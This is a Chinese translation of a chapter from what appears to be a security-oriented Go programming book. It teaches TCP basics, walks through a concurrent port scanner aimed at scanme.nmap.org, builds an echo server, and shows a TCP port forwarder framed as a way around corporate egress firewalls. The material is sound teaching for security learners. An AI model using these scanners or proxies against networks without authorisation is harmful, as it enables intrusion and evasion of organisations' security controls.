# 第2章：TCP、扫描器和代理

## 摘要

让我们从传输控制协议（Transmission Control Protocol，TCP）开始，用 Go 做些实际的应用。TCP 是面向连接的可靠通信的主流标准，也是现代网络的基础。TCP 无处不在，有完善的文档化的库、代码示例，以及通常易于理解的数据包流。要全面地评估、分析、查询和操纵网络流量，你必须理解 TCP。

作为攻击者，你应该了解 TCP 的工作原理，并能开发出可用的 TCP 组件，以便识别开放/关闭的端口，识别可能出错的结果，例如误报（如 SYN 洪泛防护），以及通过端口转发绕过出口限制。在本章中，你将学习 Go 中基本的 TCP 通信；构建一个并发且限流得当的端口扫描器；创建可用于端口转发的 TCP 代理；并重新实现 Netcat 的“巨大的安全漏洞”功能。

已经有整本整本的书在讲解 TCP 的每一个细微之处，包括数据包的结构和流程、可靠性、通信重组等。这种程度的细节超出了本书的范围。想了解更多细节，请阅读 Charles M. Kozierok 所著的《The TCP/IP Guide》（No Starch Press，2005）。

## 理解 TCP 握手

对于需要复习的读者，我们来回顾一下基础知识。图 2-1 展示了在查询端口以确定其是开放、关闭还是被过滤时，TCP 如何使用握手过程。

![图 2-1](images/2-1.png)

*图 2-1：TCP 握手原理*

如果端口是开放的，就会进行三次握手。首先，客户端发送一个 syn 数据包，表示通信开始。然后服务端以 syn-ack 响应，即对收到的 syn 包的确认，提示客户端再以 ack（对服务端响应的确认）收尾。至此就可以传输数据了。如果端口是关闭的，服务端会以 rst 包代替 syn-ack 来响应。如果流量被防火墙过滤，客户端通常不会收到服务端的任何响应。

在编写网络类工具时，理解这些响应非常重要。把工具的输出和这些底层数据包流关联起来，有助于验证你是否正确建立了网络连接，并排查潜在的问题。正如你在本章后面会看到的，如果你没有让客户端与服务端完成完整的 TCP 握手，就很容易在代码中引入 bug，导致结果不准确或有误导性。

## 通过端口转发绕过防火墙

可以配置防火墙，阻止客户端连接某些服务器和端口，同时允许访问其他的。在某些情况下，你可以借助中间系统代理连接，绕过或穿过防火墙，从而规避这些限制，这种技术称为端口转发（port forwarding）。

许多企业网络会限制内部资产与恶意站点建立 HTTP 连接。在这个例子中，假设有一个名为 `evil.com` 的恶意网站。如果员工直接浏览 `evil.com`，防火墙会阻止该请求。然而，如果员工拥有一台防火墙允许访问的外部系统（例如 `stacktitan.com`），该员工就可以利用这个被允许的域名，把连接转接到 `evil.com`。图 2-2 说明了这一概念。

![图 2-2](images/2-2.png)

*图 2-2：TCP 代理*

客户端穿过防火墙，连接到目标主机 `stacktitan.com`。该主机被配置为把连接转发到主机 `evil.com`。尽管防火墙禁止直接连接 `evil.com`，但如图所示的配置可以让客户端绕过这一保护机制，访问 `evil.com`。

你可以利用端口转发突破多种限制性的网络配置。例如，可以通过跳板机（jump box）转发流量，以访问分段的网络，或访问绑定在受限接口上的端口。

## 编写 TCP 扫描器

理解 TCP 端口交互的一种有效方法是实现一个端口扫描器。通过编写扫描器，你可以观察 TCP 握手中的各个步骤，以及遇到的状态变化所带来的影响，这些变化让你能够判断 TCP 端口是可用的，还是响应为关闭或被过滤状态。

写完基础扫描器后，你还会再写一个更快的。端口扫描器可以用单一的连续方式扫描多个端口，但当目标是扫描全部 65,535 个端口时，这会非常耗时。你将探索如何使用并发，让低效的端口扫描器更适合大规模的扫描任务。

你还可以把本节学到的并发模式应用到本书的许多其他场景，以及书外的各种场合。

### 测试端口可用性

创建端口扫描器的第一步，是了解如何从客户端向服务器发起连接。在整个示例中，你将连接并扫描 `scanme.nmap.org`，这是 Nmap 项目运行的一项服务。

> **注意**：这是 Nmap 的作者 Fyodor 提供的免费服务，但你在扫描时要有礼貌。他请求：“不要对服务器攻击得太猛。一天扫几次没问题，但不要一天扫 100 次。”

为此，你将使用 Go 的 `net` 包中的 `net.Dial(network, address string)`。

第一个参数是一个字符串，用于标识要发起的连接类型。这是因为 `Dial` 不仅适用于 TCP，也能创建使用 Unix socket、UDP 以及只存在于你脑子里的第 4 层协议的连接（作者们走过这条路，只能说 TCP 非常好用）。可以提供的字符串有很多，但为简洁起见，这里使用字符串 `tcp`。

第二个参数告诉 `Dial(network, address string)` 要连接的主机。注意，这是单个字符串，而不是字符串加整数。对于 IPv4/TCP 连接，该字符串的形式为 `host:port`。例如，要连接 `scanme.nmap.org` 的 TCP 80 端口，就提供 `scanme.nmap.org:80`。

现在你知道了如何创建连接，但如何知道连接是否成功呢？答案是通过错误检查：`Dial(network, address string)` 返回 `Conn` 和 `error`，如果连接成功，`error` 为 `nil`。因此，要验证连接，只需检查 `error` 是否等于 `nil`。

至此，你已经具备构建单端口扫描器所需的全部要素，尽管这个扫描器不太礼貌。清单 2-1 展示了如何把它们组合起来。（所有以 `/` 为根路径的代码清单，都位于所提供的 GitHub 仓库 https://github.com/blackhat-go/bhg/ 下。）

```go
package main

import (
	"fmt"
	"net"
)

func main() {
	_, err := net.Dial("tcp", "scanme.nmap.org:80")
	if err == nil {
		fmt.Println("Connection successful")
	}
}
```

*清单 2-1：只扫描一个端口的基础端口扫描器（[/ch-2/dial/main.go](https://github.com/blackhat-go/bhg/blob/master/ch-2/dial/main.go)）*

运行这段代码。只要你能访问互联网，就应该看到 `Connection successful`。

### 非并发扫描

一次只扫描一个端口没什么用，效率也肯定不高。TCP 端口范围是 1 到 65535；但为了测试，我们只扫描 1 到 1024 号端口。为此可以使用 `for` 循环：

```go
for i := 1; i <= 1024; i++ {
}
```

现在你有了一个 `int`，但别忘了，`Dial(network, address string)` 的第二个参数需要的是字符串。至少有两种方法可以把整数转换为字符串。一种是使用字符串转换包 `strconv`。另一种是使用 `fmt` 包中的 `Sprintf(format string, a ...interface{})`，它（和 C 语言中的同类函数相似）返回由格式字符串生成的字符串。

用清单 2-2 的代码创建一个新文件，确保循环和字符串生成都能正常工作。运行这段代码应该会打印 1024 行，但不必特意去数。

```go
package main

import (
	"fmt"
)

func main() {
	for i := 1; i <= 1024; i++ {
		address := fmt.Sprintf("scanme.nmap.org:%d", i)
		fmt.Println(address)
	}
}
```

*清单 2-2：扫描 scanme.nmap.org 的 1024 个端口（[/ch-2/tcp-scanner-slow/main.go](https://github.com/blackhat-go/bhg/blob/master/ch-2/tcp-scanner-slow/main.go)）*

剩下的就是把上面示例中的 `address` 变量传入 `Dial(network, address string)`，并执行与上一节相同的错误检查来测试端口可用性。你还应该添加一些逻辑，在连接成功时关闭连接，这样连接就不会一直开着。善始善终地结束（FIN）连接才是有礼貌的做法（译注：FIN 是 TCP 用于结束连接的标志，这里一语双关）。为此，需要对 `Conn` 调用 `Close()`。清单 2-3 展示了完整的端口扫描器。

```go
package main

import (
	"fmt"
	"net"
)

func main() {
	for i := 1; i <= 1024; i++ {
		address := fmt.Sprintf("scanme.nmap.org:%d", i)
		conn, err := net.Dial("tcp", address)
		if err != nil {
			// port is closed or filtered.
			continue
		}
		conn.Close()
		fmt.Printf("%d open\n", i)
	}
}
```

*清单 2-3：完整的端口扫描器（[/ch-2/tcp-scanner-slow/main.go](https://github.com/blackhat-go/bhg/blob/master/ch-2/tcp-scanner-slow/main.go)）*

编译并执行这段代码，对目标进行一次轻量扫描。你应该会看到几个开放的端口。

### 并发扫描

上一个扫描器是在单次运行中依次扫描多个端口（原文用 in a single go 玩了个双关）。而你现在的目标是并发地扫描多个端口，这会让端口扫描器更快。为此，你将利用 goroutine 的威力。Go 允许你创建系统所能承受的任意多个 goroutine，仅受可用内存的限制。

#### “太快”的扫描器版本

创建并发运行的端口扫描器，最朴素的做法是把对 `Dial(network, address string)` 的调用包在一个 goroutine 里。为了从自然后果中学习，请把清单 2-4 的代码保存为新文件 `scan-too-fast.go` 并执行。

```go
package main

import (
	"fmt"
	"net"
)

func main() {
	for i := 1; i <= 1024; i++ {
		go func(j int) {
			address := fmt.Sprintf("scanme.nmap.org:%d", j)
			conn, err := net.Dial("tcp", address)
			if err != nil {
				return
			}
			conn.Close()
			fmt.Printf("%d open\n", j)
		}(i)
	}
}
```

*清单 2-4：速度过快的扫描器（[/ch-2/tcp-scanner-too-fast/main.go](https://github.com/blackhat-go/bhg/blob/master/ch-2/tcp-scanner-too-fast/main.go)）*

运行这段代码后，你应该会观察到程序几乎立即退出：

```bash
$ time ./tcp-scanner-too-fast
./tcp-scanner-too-fast  0.00s user 0.00s system 90% cpu 0.004 total
```

你刚运行的代码为每个连接启动了一个 goroutine，而 main goroutine 并不知道要等待连接完成。因此，`for` 循环一结束，代码就完成并退出了，这可能比代码与目标端口之间的网络数据包交换还要快。对于数据包仍在传输途中的端口，你可能得不到准确的结果。

有几种方法可以修正。一种是使用 `sync` 包中的 `WaitGroup`，它是一种线程安全地控制并发的方式。`WaitGroup` 是结构体类型，可以像下面这样创建：

```go
var wg sync.WaitGroup
```

创建 `WaitGroup` 之后，就可以调用这个结构体的几个方法了。第一个是 `Add(int)`，它把内部计数器增加所传入的数值。接下来是 `Done()`，它把计数器减一。最后是 `Wait()`，它会阻塞调用它的 goroutine，在内部计数器归零之前不允许继续执行。组合这几个调用，就能确保 main goroutine 等待所有连接完成。

#### 使用 `WaitGroup` 的同步扫描

清单 2-5 展示了同样的端口扫描程序，只是 goroutine 的实现方式不同。

```go
package main

import (
	"fmt"
	"net"
	"sync"
)

func main() {
	❶ var wg sync.WaitGroup
	for i := 1; i <= 1024; i++ {
		❷ wg.Add(1)
		go func(j int) {
			❸ defer wg.Done()
			address := fmt.Sprintf("scanme.nmap.org:%d", j)
			conn, err := net.Dial("tcp", address)
			if err != nil {
				return
			}
			conn.Close()
			fmt.Printf("%d open\n", j)
		}(i)
	}
	❹ wg.Wait()
}
```

*清单 2-5：使用 `WaitGroup` 的同步扫描器（[/ch-2/tcp-scanner-wg-too-fast/main.go](https://github.com/blackhat-go/bhg/blob/master/ch-2/tcp-scanner-wg-too-fast/main.go)）*

这一版代码与最初的版本基本相同，不同之处是增加了显式跟踪剩余工作量的代码。在这个版本中，你创建了用作同步计数器的 `sync.WaitGroup` ❶，每次创建 goroutine 去扫描端口时，通过 `wg.Add(1)` 递增计数器 ❷，并用 defer 语句调用 `wg.Done()`，每完成一个工作单元就把计数器递减 ❸。`main()` 函数调用 `wg.Wait()`，它会一直阻塞，直到所有工作完成、计数器回到零 ❹。

这个版本的程序更好，但仍然不正确。如果你针对多个主机多次运行，可能会看到不一致的结果。同时扫描过多的主机或端口，可能导致网络或系统的限制扭曲你的结果。请继续，把代码中的 1024 改成 65535，并把目标服务器改为本机 127.0.0.1。如果愿意，你可以用 Wireshark 或 tcpdump 查看这些连接被打开的速度有多快。

#### 使用工作池的端口扫描

为避免结果不一致，你将使用 goroutine 池来管理并发执行的工作。你会用 `for` 循环创建一定数量的 worker goroutine 作为资源池。然后，在 `main()` 所在的“线程”中，使用通道来提供工作。

首先，创建一个新程序，它有 100 个 worker，消费一个 `int` 类型的通道，并把收到的数字打印到屏幕上。你仍然使用 `WaitGroup` 来阻塞执行。先写好 main 函数的初始代码框架，然后在它上方写出清单 2-6 所示的函数。

```go
func worker(ports chan int, wg *sync.WaitGroup) {
	for p := range ports {
		fmt.Println(p)
		wg.Done()
	}
}
```

*清单 2-6：处理工作的 worker 函数*

`worker(int, *sync.WaitGroup)` 函数接收两个参数：一个 `int` 类型的通道和一个指向 `WaitGroup` 的指针。通道用来接收工作，`WaitGroup` 用来跟踪单个工作项何时完成。

现在，添加清单 2-7 所示的 `main()` 函数，它负责管理工作量，并把工作提供给 `worker(int, *sync.WaitGroup)` 函数。

```go
package main

import (
	"fmt"
	"sync"
)

func worker(ports chan int, wg *sync.WaitGroup) {
	❶ for p := range ports {
		fmt.Println(p)
		wg.Done()
	}
}

func main() {
	❷ ports := make(chan int, 100)
	var wg sync.WaitGroup
	❸ for i := 0; i < cap(ports); i++ {
		go worker(ports, &wg)
	}
	for i := 1; i <= 1024; i++ {
		wg.Add(1)
		❹ ports <- i
	}
	wg.Wait()
	❺ close(ports)
}
```

*清单 2-7：基本的工作池（[/ch-2/tcp-sync-scanner/main.go](https://github.com/blackhat-go/bhg/blob/master/ch-2/tcp-sync-scanner/main.go)）*

首先，使用 `make()` ❷ 创建通道。这里给 `make()` 传入了第二个参数，即 `int` 值 100。这让通道成为带缓冲的，意味着你可以在无需等待接收方读取的情况下向它发送数据。带缓冲的通道非常适合维护和跟踪多个生产者与消费者的工作。你把通道容量限定为 100，也就是说，发送方在通道容纳了 100 个数据项之后才会阻塞。这会略微提升性能，因为所有 worker 可以立即启动。

接下来，使用 `for` 循环 ❸ 启动所需数量的 worker，本例中是 100 个。在 `worker(int, *sync.WaitGroup)` 函数中，使用 `range` ❶ 持续地从 `ports` 通道接收数据，循环直到通道被关闭。注意，worker 目前还没有做任何实际工作，这很快就会补上。在 `main()` 函数中按顺序遍历端口，通过 `ports` 通道 ❹ 把端口发送给 worker。所有工作完成后，关闭通道 ❺。

构建并执行这个程序后，你会看到数字被打印到屏幕上。你可能会注意到一个有趣的现象：这些数字的打印没有特定顺序。欢迎来到精彩的并行世界。

#### 多通道通信

要完成端口扫描器，你可以把本节前面的代码接入进来，它能正常工作。然而，因为扫描器不会按顺序检查端口，所以打印出来的端口是无序的。要解决这个问题，你需要用单独的线程把端口扫描的结果传回主线程，在打印之前对端口排序。这一修改的另一个好处是，你可以完全去掉对 `WaitGroup` 的依赖，因为你有了另一种跟踪完成情况的方法。例如，如果你扫描 1024 个端口，就要向 worker 通道发送 1024 次，同时需要把这些工作的结果 1024 次发回主线程。因为发送的工作单元数量与收到的结果数量相同，所以程序能够知道何时关闭通道，并随后关闭 worker。

清单 2-8 演示了这一修改，它完成了端口扫描器。

```go
package main

import (
	"fmt"
	"net"
	"sort"
)

❶ func worker(ports, results chan int) {
	for p := range ports {
		address := fmt.Sprintf("scanme.nmap.org:%d", p)
		conn, err := net.Dial("tcp", address)
		if err != nil {
			❷ results <- 0
			continue
		}
		conn.Close()
		❸ results <- p
	}
}

func main() {
	ports := make(chan int, 100)
	❹ results := make(chan int)
	❺ var openports []int

	for i := 0; i < cap(ports); i++ {
		go worker(ports, results)
	}

	❻ go func() {
		for i := 1; i <= 1024; i++ {
			ports <- i
		}
	}()

	❼ for i := 0; i < 1024; i++ {
		port := <-results
		if port != 0 {
			openports = append(openports, port)
		}
	}

	close(ports)
	close(results)
	❽ sort.Ints(openports)
	for _, port := range openports {
		fmt.Printf("%d open\n", port)
	}
}
```

*清单 2-8：使用多个通道的端口扫描（[/ch-2/tcp-scanner-final/main.go](https://github.com/blackhat-go/bhg/blob/master/ch-2/tcp-scanner-final/main.go)）*

`worker(ports, results chan int)` 函数被修改为接收两个通道 ❶；其余逻辑基本相同，只是如果端口关闭，就发送 0 ❷，如果端口开放，就发送该端口号 ❸。此外，你还创建了一个单独的通道，用来把结果从 worker 传回主线程 ❹。然后用切片 ❺ 存放结果，以便之后排序。接下来，需要在单独的 goroutine 中向 worker 发送端口 ❻，因为结果收集循环必须先启动，超过 100 个的工作才能继续下发。

结果收集循环 ❼ 从 `results` 通道接收 1024 次。如果端口不等于 0，就把它追加到切片中。关闭通道之后，使用 `sort` ❽ 对开放端口的切片排序。剩下的就是遍历切片，把开放的端口打印到屏幕上。

这样就得到了一个高效的端口扫描器。花点时间摆弄一下这段代码，特别是 worker 的数量。数量越多，程序执行应该越快。但如果 worker 加得太多，结果就可能变得不可靠。当你编写供他人使用的工具时，应该选用一个以可靠性优先于速度的合理默认值。不过，你也应该允许用户通过选项自行指定 worker 的数量。

你可以对这个程序做几处改进。首先，你为每个被扫描的端口都向 `results` 通道发送了数据，而这并非必要。替代方案需要稍复杂一点的代码，它使用额外的通道，不仅用于跟踪 worker，还通过确保所有结果都收集完毕来防止竞争条件。由于这是入门性的一章，我们有意把它省略了；不过别担心！我们会在第 3 章介绍这种模式。其次，你可能希望扫描器能解析端口字符串，例如 `80,443,8080,21-25`，就像可以传给 Nmap 的那种。如果想看这方面的实现，请参阅 [https://github.com/blackhat-go/bhg/blob/master/ch-2/scanner-port-format/](https://github.com/blackhat-go/bhg/blob/master/ch-2/scanner-port-format/)。我们把它留作练习，供你探索。

## 构建 TCP 代理

使用 Go 内置的 `net` 包，可以实现所有基于 TCP 的通信。上一节主要从客户端的角度使用 `net` 包，本节将用它来创建 TCP 服务器并传输数据。我们首先构建必不可少的回显（echo）服务器，即只把收到的内容原样回送给客户端的服务器；随后是两个通用得多的程序：TCP 端口转发器，以及重新实现 Netcat 用于远程命令执行的“巨大的安全漏洞”。

### 使用 `io.Reader` 和 `io.Writer`

要创建本节的示例，你需要用到两个重要的类型，它们对几乎所有输入/输出（I/O）任务都至关重要，无论你使用的是 TCP、HTTP、文件系统还是其他任何方式：`io.Reader` 和 `io.Writer`。这两个类型是 Go 内置 `io` 包的一部分，是任何本地或网络数据传输的基石。Go 的文档对它们的定义如下：

```go
type Reader interface {
	Read(p []byte) (n int, err error)
}

type Writer interface {
	Write(p []byte) (n int, err error)
}
```

两个类型都定义为接口，这意味着它们不能被直接实例化。每个类型都包含一个导出函数的定义：`Read` 或 `Write`。如第 1 章所述，你可以把这些函数看作抽象方法，必须在某个类型上实现它们，该类型才能被视为 `Reader` 或 `Writer`。例如，下面这个刻意构造的类型满足了这一约定，可以用在任何接受 `Reader` 的地方：

```go
type FooReader struct {}

func (fooReader *FooReader) Read(p []byte) (int, error) {
	// Read some data from somewhere, anywhere.
	return len(dataReadFromSomewhere), nil
}
```

同样的思路也适用于 `Writer` 接口：

```go
type FooWriter struct {}

func (fooWriter *FooWriter) Write(p []byte) (int, error) {
	// Write data somewhere.
	return len(dataWrittenSomewhere), nil
}
```

利用这些知识，我们来创建一个半实用的东西：封装了 stdin 和 stdout 的自定义 `Reader` 和 `Writer`。这段代码有些刻意，因为 Go 的 `os.Stdin` 和 `os.Stdout` 类型本身已经充当了 `Reader` 和 `Writer`，但如果你不时地重新造一次轮子，就什么也学不到，不是吗？

清单 2-9 展示了完整的实现，后面附有说明。

```go
package main

import (
	"fmt"
	"log"
	"os"
)

// FooReader defines an io.Reader to read from stdin.
❶ type FooReader struct{}

// Read reads data from stdin.
❷ func (fooReader *FooReader) Read(b []byte) (int, error) {
	fmt.Print("in > ")
	return os.Stdin.Read(b)❸
}

// FooWriter defines an io.Writer to write to Stdout.
❹ type FooWriter struct{}

// Write writes data to Stdout.
❺ func (fooWriter *FooWriter) Write(b []byte) (int, error) {
	fmt.Print("out> ")
	return os.Stdout.Write(b)❻
}

func main() {
	// Instantiate reader and writer.
	var (
		reader FooReader
		writer FooWriter
	)

	// Create buffer to hold input/output.
	❼ input := make([]byte, 4096)

	// Use reader to read input.
	s, err := reader.Read(input)❽
	if err != nil {
		log.Fatalln("Unable to read data")
	}
	fmt.Printf("Read %d bytes from stdin\n", s)

	// Use writer to write output.
	s, err = writer.Write(input)❾
	if err != nil {
		log.Fatalln("Unable to write data")
	}
	fmt.Printf("Wrote %d bytes to stdout\n", s)
}
```

*清单 2-9：reader 和 writer 的演示（[/ch-2/io-example/main.go](https://github.com/blackhat-go/bhg/blob/master/ch-2/io-example/main.go)）*

这段代码定义了两个自定义类型：`FooReader` ❶ 和 `FooWriter` ❹。在每个类型上，你都定义了具体的实现：为 `FooReader` 实现 `Read([]byte)` 函数 ❷，为 `FooWriter` 实现 `Write([]byte)` 函数 ❺。在这个例子中，两个函数都是从 stdin 读取 ❸，并写入 stdout ❻。

注意，`FooReader` 和 `os.Stdin` 上的 `Read` 函数都返回数据长度和可能出现的错误。数据本身被复制到传给函数的字节切片中。这与本节前面给出的 `Reader` 接口原型定义一致。`main()` 函数创建了这个切片（命名为 `input`）❼，然后在对 `FooReader.Read([]byte)` ❽ 和 `FooWriter.Write([]byte)` ❾ 的调用中使用它。（译注：原书此处误写为 `FooReader.Write([]byte)`。）

程序的一次示例运行结果如下：

```bash
$ go run main.go
in > hello world!!!
Read 15 bytes from stdin
out> hello world!!!
Wrote 4096 bytes to stdout
```

把数据从 `Reader` 复制到 `Writer` 是相当常见的模式，以至于 Go 的 `io` 包包含了一个 `Copy()` 函数，可用来简化 `main()` 函数。该函数的原型如下：

```go
func Copy(dst io.Writer, src io.Reader) (written int64, error)
```

这个便捷函数让你可以实现与之前相同的程序行为，只需用清单 2-10 的代码替换 `main()` 函数。

```go
func main() {
	var (
		reader FooReader
		writer FooWriter
	)

	if _, err := io.Copy(&writer, &reader)❶; err != nil {
		log.Fatalln("Unable to read/write data")
	}
}
```

*清单 2-10：使用 `io.Copy`（[/ch-2/copy-example/main.go](https://github.com/blackhat-go/bhg/blob/master/ch-2/copy-example/main.go)）*

注意，对 `reader.Read([]byte)` 和 `writer.Write([]byte)` 的显式调用，已经被对 `io.Copy(writer, reader)` 的一次调用 ❶ 取代。在内部，`io.Copy(writer, reader)` 会调用所提供 reader 的 `Read([]byte)` 函数，触发 `FooReader` 从 stdin 读取。随后，`io.Copy(writer, reader)` 调用所提供 writer 的 `Write([]byte)` 函数，也就是调用你的 `FooWriter`，由它把数据写入 stdout。本质上，`io.Copy(writer, reader)` 处理了先读后写的顺序过程，省去了所有琐碎的细节。

这一介绍性的小节绝非对 Go 的 I/O 和接口的全面介绍。Go 的标准包中有许多便捷函数以及自定义的 reader 和 writer。在大多数情况下，Go 的标准包已经包含了完成最常见任务所需的全部基本实现。在下一节中，让我们探索如何把这些基础知识应用到 TCP 通信中，最终运用你所学的能力，开发出现实中可用的工具。

### 创建 Echo 服务器

和大多数语言的惯例一样，你将从构建一个 echo 服务器开始，学习如何通过 socket 读写数据。为此，你将使用 `net.Conn`，即 Go 面向流的网络连接，我们在构建端口扫描器时已经介绍过它。根据 Go 对该数据类型的文档，`Conn` 实现了 `Reader` 和 `Writer` 接口所定义的 `Read([]byte)` 和 `Write([]byte)` 函数。因此，`Conn` 既是 `Reader` 又是 `Writer`（是的，这是可行的）。这在逻辑上说得通，因为 TCP 连接是双向的，既可以用来发送（写）数据，也可以用来接收（读）数据。

创建 `Conn` 实例之后，你就能通过 TCP socket 发送和接收数据。然而，TCP 服务器不能凭空制造连接，必须由客户端建立连接。在 Go 中，可以先使用 `net.Listen(network, address string)` 在特定端口上开启一个 TCP 监听器。一旦客户端连接，`Accept()` 方法就会创建并返回一个 `Conn` 对象，你可以用它来接收和发送数据。

清单 2-11 展示了服务器实现的完整示例。为了清晰起见，我们在代码中添加了行内注释。不必担心无法理解全部代码，因为我们马上就会逐段拆解。

```go
package main

import (
	"io"
	"log"
	"net"
)

// echo is a handler function that simply echoes received data.
func echo(conn net.Conn) {
	defer conn.Close()

	// Create a buffer to store received data.
	b := make([]byte, 512)
	❶ for {
		// Receive data via conn.Read into a buffer.
		size, err := conn.Read❷(b[0:])
		if err == io.EOF {
			log.Println("Client disconnected")
			break
		}
		if err != nil {
			log.Println("Unexpected error")
			break
		}
		log.Printf("Received %d bytes: %s", size, string(b))

		// Send data via conn.Write.
		log.Println("Writing data")
		if _, err := conn.Write❸(b[0:size]); err != nil {
			log.Fatalln("Unable to write data")
		}
	}
}

func main() {
	// Bind to TCP port 20080 on all interfaces.
	❹ listener, err := net.Listen("tcp", ":20080")
	if err != nil {
		log.Fatalln("Unable to bind to port")
	}
	log.Println("Listening on 0.0.0.0:20080")
	❺ for {
		// Wait for connection. Create net.Conn on connection established.
		❻ conn, err := listener.Accept()
		log.Println("Received connection")
		if err != nil {
			log.Fatalln("Unable to accept connection")
		}
		// Handle the connection. Using goroutine for concurrency.
		❼ go echo(conn)
	}
}
```

*清单 2-11：基本的 echo 服务器（[/ch-2/echo-server/main.go](https://github.com/blackhat-go/bhg/blob/master/ch-2/echo-server/main.go)）*

清单 2-11 首先定义了名为 `echo(net.Conn)` 的函数，它接收一个 `Conn` 实例作为参数。它充当连接处理器，执行所有必要的 I/O。该函数无限循环 ❶，使用缓冲区从连接中读 ❷ 数据并向连接写 ❸ 数据。数据被读入名为 `b` 的变量，随后又被写回连接。

现在需要设置一个调用处理器的监听器。如前所述，服务器不能凭空制造连接，而必须监听客户端的连接。因此，使用 `net.Listen(network, address string)` 函数在所有接口上启动一个绑定到 20080 端口的 tcp 监听器 ❹。

接下来，一个无限循环 ❺ 确保服务器在收到一个连接之后，仍会继续监听连接。在这个循环中，调用 `listener.Accept()` ❻，该函数会阻塞执行，等待客户端连接。当客户端连接时，该函数返回一个 `Conn` 实例。回想一下本节前面的讨论，`Conn` 既是 `Reader` 又是 `Writer`（它实现了 `Read([]byte)` 和 `Write([]byte)` 接口方法）。

随后，`Conn` 实例被传给 `echo(net.Conn)` 处理函数 ❼。这个调用以 `go` 关键字开头，使其成为并发调用，这样其他连接就不会因等待处理函数完成而被阻塞。对于这样简单的服务器，这可能有点大材小用，但我们再次这样写，是为了展示 Go 并发模式的简洁，以防你还没有体会到。此时，有两个轻量级线程在并发运行：

- 主线程回到循环，阻塞在 `listener.Accept()`，等待另一个连接。
- 处理器 goroutine 的执行已转入 `echo(net.Conn)` 函数，继续运行并处理数据。

下面是使用 Telnet 作为连接客户端的示例：

```bash
$ telnet localhost 20080
Trying 127.0.0.1...
Connected to localhost.
Escape character is '^]'.
test of the echo server
test of the echo server
```

服务器产生如下标准输出：

```bash
$ go run main.go
2020/01/01 06:22:09 Listening on 0.0.0.0:20080
2020/01/01 06:22:14 Received connection
2020/01/01 06:22:18 Received 25 bytes: test of the echo server
2020/01/01 06:22:18 Writing data
```

革命性吧？一个把客户端发来的内容原封不动地回送给客户端的服务器。多么有用、多么令人兴奋的例子！生逢其时啊。

### 通过创建带缓冲的监听器来改进代码

清单 2-11 中的示例运行得很好，但它依赖相当底层的函数调用、缓冲区跟踪和循环读写。这是一个相当乏味且容易出错的过程。幸运的是，Go 中还有其他的包可以简化这一过程，降低代码的复杂度。具体来说，就是 `bufio` 包，它封装了 `Reader` 和 `Writer`，创建出带缓冲的 I/O 机制。更新后的 `echo(net.Conn)` 函数详见下面的代码，改动的说明在其后：

```go
func echo(conn net.Conn) {
	defer conn.Close()

	❶ reader := bufio.NewReader(conn)
	s, err := reader.ReadString('\n')❷
	if err != nil {
		log.Fatalln("Unable to read data")
	}
	log.Printf("Read %d bytes: %s", len(s), s)

	log.Println("Writing data")
	❸ writer := bufio.NewWriter(conn)
	if _, err := writer.WriteString(s)❹; err != nil {
		log.Fatalln("Unable to write data")
	}
	❺ writer.Flush()
}
```

你不再直接对 `Conn` 实例调用 `Read([]byte)` 和 `Write([]byte)` 函数，而是通过 `NewReader(io.Reader)` ❶ 和 `NewWriter(io.Writer)` ❸ 初始化新的带缓冲的 `Reader` 和 `Writer`。这两个调用都接收一个现有的 `Reader` 和 `Writer` 作为参数（记住，`Conn` 类型实现了必要的函数，因此既可视为 `Reader` 又可视为 `Writer`）。

这两个带缓冲的实例都包含用于读写字符串数据的配套函数。`ReadString(byte)` ❷ 接收一个分隔符字符，用来标示读到哪里为止，而 `WriteString(byte)` ❹ 把字符串写入 socket。写数据时，需要显式调用 `writer.Flush()` ❺，把所有数据冲刷写入底层的 writer（本例中是一个 `Conn` 实例）。

尽管前面的示例通过使用带缓冲的 I/O 简化了过程，但你还可以把它重构为使用 `Copy(Writer, Reader)` 这个便捷函数。回想一下，该函数以目标 `Writer` 和源 `Reader` 作为输入，仅仅是把数据从源复制到目标。

在这个例子中，你把 `conn` 变量同时作为源和目标传入，因为要在已建立的连接上把内容回送回去：

```go
func echo(conn net.Conn) {
	defer conn.Close()
	// Copy data from io.Reader to io.Writer via io.Copy().
	if _, err := io.Copy(conn, conn); err != nil {
		log.Fatalln("Unable to read/write data")
	}
}
```

你已经探讨了 I/O 的基础知识，并把它应用到了 TCP 服务器上。现在是时候转向更实用、更贴近实际的例子了。

### 代理 TCP 客户端

有了扎实的基础，你就可以运用到目前为止学到的知识，创建一个简单的端口转发器，通过中间服务或主机代理连接。如本章前面所述，这对于规避限制性的出口控制，或利用某个系统绕过网络分段，都很有用。

在给出代码之前，先考虑一个虚构但贴近现实的问题：乔（Joe）是个表现不佳的员工，在 ACME Inc. 担任业务分析师，靠着简历里的一点夸大拿着可观的薪水。（他真的上过常春藤盟校吗？乔，这可不太道德。）乔缺乏上进心，唯一能与之匹敌的是他对猫的热爱，以至于他在家里装了猫咪摄像头，并架设了网站 `joescatcam.website`，这样就能远程监视那些满身毛屑的毛球。但有一个问题：ACME 盯上乔了。他们不喜欢他 7x24 小时用 4K 超高清直播猫咪，占用宝贵的 ACME 网络带宽。ACME 甚至屏蔽了员工访问乔的猫咪摄像头网站。

乔有了个主意。“如果我在自己控制的互联网主机上设置一个端口转发器，”乔说，“再强制把来自这台主机的所有流量重定向到 joescatcam.website 呢？”第二天上班时，乔确认了自己可以访问托管在 `joesproxy.com` 域名下的个人网站。乔翘掉了下午的会议，去了一家咖啡店，很快就为他的问题写出了解决方案。他将把 http://joesproxy.com 收到的所有流量转发到 [http://joescatcam.website](http://joescatcam.website)。

下面是乔的代码，他在 `joesproxy.com` 服务器上运行它：

```go
func handle(src net.Conn) {
	dst, err := net.Dial("tcp", "joescatcam.website:80")❶
	if err != nil {
		log.Fatalln("Unable to connect to our unreachable host")
	}
	defer dst.Close()
	// Run in goroutine to prevent io.Copy from blocking
	❷ go func() {
		// Copy our source's output to the destination
		if _, err := io.Copy(dst, src)❸; err != nil {
			log.Fatalln(err)
		}
	}()
	// Copy our destination's output back to our source
	if _, err := io.Copy(src, dst)❹; err != nil {
		log.Fatalln(err)
	}
}

func main() {
	// Listen on local port 80
	listener, err := net.Listen("tcp", ":80")
	if err != nil {
		log.Fatalln("Unable to bind to port")
	}
	for {
		conn, err := listener.Accept()
		if err != nil {
			log.Fatalln("Unable to accept connection")
		}
		go handle(conn)
	}
}
```

